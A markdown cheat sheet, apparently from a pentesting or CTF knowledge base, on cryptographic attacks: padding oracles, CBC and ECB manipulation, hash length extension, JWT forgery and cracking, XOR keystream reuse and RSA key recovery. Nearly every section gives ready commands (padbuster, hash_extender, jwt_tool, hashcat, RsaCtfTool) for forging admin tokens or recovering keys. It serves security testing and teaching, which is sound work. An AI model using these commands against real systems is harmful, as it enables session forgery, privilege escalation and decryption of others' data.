---
title: "Cryptography Attacks Cheat Sheet: RSA, XOR and Padding Oracles"
description: >-
  Cryptographic attack examples for padding oracles, hash length extension, JWTs, XOR and stream ciphers, known plaintext and RSA weaknesses.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Crypto Attacks

## Crypto Attacks — Cheat Sheet

{% hint style="info" %}
**What are Crypto Attacks?**

Cryptographic weaknesses usually arise from construction or key-management choices rather than broken encodings. Distinguish confidentiality, integrity, and authenticity, then test the exact operation and failure behavior involved.
{% endhint %}

<details open>

<summary>CBC Padding Oracle &amp; Block Cipher Modes</summary>

{% code title="Distinguishable padding-error vs decryption-error responses" overflow="wrap" %}
```text
padbuster http://target/page "$ENC_COOKIE" 16 -cookies "session=$ENC_COOKIE"
```
{% endcode %}

{% code title="Privilege escalation by crafting authenticated-looking tokens" overflow="wrap" %}
```text
padbuster http://target/page "$ENC" 16 -cookies "session=$ENC" -plaintext "user=admin&role=admin"
```
{% endcode %}

{% code title="Tamper a known field (e.g. admin=0 -&gt; admin=1) without the key" overflow="wrap" %}
```text
C'[i] = C[i] XOR P[i] XOR P'[i]   (CBC bit-flip on preceding block)
```
{% endcode %}

{% code title="ECB mode (no IV chaining) — reorder fields to escalate" overflow="wrap" %}
```text
blocks = [ct[i:i+16] for i in range(0,len(ct),16)]   # then swap/duplicate blocks
```
{% endcode %}

{% code title="Encryption oracle that encrypts attacker-prefixed input under ECB" overflow="wrap" %}
```text
payload = 'A'*16 + 'admin' + '\x0b'*11   # align target value to a block boundary
```
{% endcode %}

{% code title="ECB oracle of form Enc(attacker_input || secret)" overflow="wrap" %}
```bash
for b in range(256): send(prefix + bytes([b])); detect repeated ciphertext block
```
{% endcode %}

</details>

<details open>

<summary>Hash Length Extension</summary>

{% code title="Server validates with MAC = H(secret || data); --secret is key length" overflow="wrap" %}
```text
hash_extender --data "$ORIG_DATA" --secret 16 --append "&admin=true" --signature $KNOWN_MAC --format sha256
```
{% endcode %}

{% code title="Try multiple key lengths (-k 8..64) when secret size unknown" overflow="wrap" %}
```text
hashpump -s $KNOWN_SIG -d "$ORIG_DATA" -a "&admin=true" -k 16
```
{% endcode %}

{% code title="Understand why HMAC and SHA-3/keyed-BLAKE2 resist this" overflow="wrap" %}
```text
glue = orig_data + md5_padding(len(secret)+len(orig_data)) + append
```
{% endcode %}

{% code title="Remediation guidance for the engagement" overflow="wrap" %}
```text
Fix: use HMAC-SHA256(key, msg) instead of H(key||msg)
```
{% endcode %}

</details>

<details open>

<summary>JWT Attacks</summary>

{% code title="Libraries that don&#x27;t enforce an expected algorithm" overflow="wrap" %}
```text
{"alg":"none","typ":"JWT"}  ->  base64url(header) + "." + base64url(payload) + "."
```
{% endcode %}

{% code title="HS256 tokens with guessable/short secrets" overflow="wrap" %}
```bash
hashcat -a 0 -m 16500 jwt.txt wordlist.txt
```
{% endcode %}

{% code title="All-in-one JWT auditing" overflow="wrap" %}
```bash
jwt_tool $JWT -C -d wordlist.txt   # then  jwt_tool $JWT -S hs256 -p "secret"
```
{% endcode %}

{% code title="Server uses one verify call for both RSA and HMAC; public key obtainable" overflow="wrap" %}
```bash
jwt_tool $JWT -X k -pk public.pem   (RS256 -> HS256 confusion)
```
{% endcode %}

{% code title="Servers that trust header-supplied key material/locations" overflow="wrap" %}
```text
{"alg":"HS256","jwk":{...}} or {"kid":"../../dev/null"} / {"jku":"https://attacker/jwks.json"}
```
{% endcode %}

</details>

<details open>

<summary>XOR &amp; Stream Cipher / Known-Plaintext</summary>

{% code title="XOR cipher or stream cipher with known structure" overflow="wrap" %}
```text
key = bytes(c ^ p for c, p in zip(ciphertext, known_plaintext))
```
{% endcode %}

{% code title="AES-CTR/ChaCha/RC4 with a repeated nonce or static key" overflow="wrap" %}
```text
C1 XOR C2 = P1 XOR P2   (two-time pad / keystream reuse)
```
{% endcode %}

{% code title="Short repeating-key XOR after keysize is found via Hamming distance" overflow="wrap" %}
```text
best_key = max(range(256), key=lambda k: english_score(bytes(b^k for b in ct)))
```
{% endcode %}

{% code title="Recovering both plaintexts from keystream reuse" overflow="wrap" %}
```text
P[i] = C[i] XOR keystream[i % len(keystream)]   # crib-drag guessed words
```
{% endcode %}

</details>

<details open>

<summary>RSA Attacks</summary>

{% code title="Textbook RSA with e=3 and short messages" overflow="wrap" %}
```text
m = gmpy2.iroot(c, e)[0]   # when c < n and m^e < n (no padding, small e)
```
{% endcode %}

{% code title="Same unpadded plaintext sent under e different public keys" overflow="wrap" %}
```text
Hastad: CRT-combine c1,c2,c3 (same m, e=3, distinct n) then iroot(_, 3)
```
{% endcode %}

{% code title="One modulus reused with different public exponents" overflow="wrap" %}
```text
g=gcd(e1,e2); s=egcd(e1,e2); m = (pow(c1,a,n)*pow(c2,b,n)) % n  for a*e1+b*e2=1
```
{% endcode %}

{% code title="Suspiciously large public exponent e (a sign of small d)" overflow="wrap" %}
```text
RsaCtfTool --publickey key.pub --uncipherfile cipher.bin --attack wiener
```
{% endcode %}

{% code title="Unknown weakness — let the tool fingerprint it" overflow="wrap" %}
```text
RsaCtfTool --publickey *.pub --private --attack all
```
{% endcode %}

{% code title="Many keys from poor entropy — scale with batchgcd" overflow="wrap" %}
```text
p = gcd(n1, n2)  then q = n1 // p; d = inverse(e, (p-1)*(q-1))
```
{% endcode %}

</details>
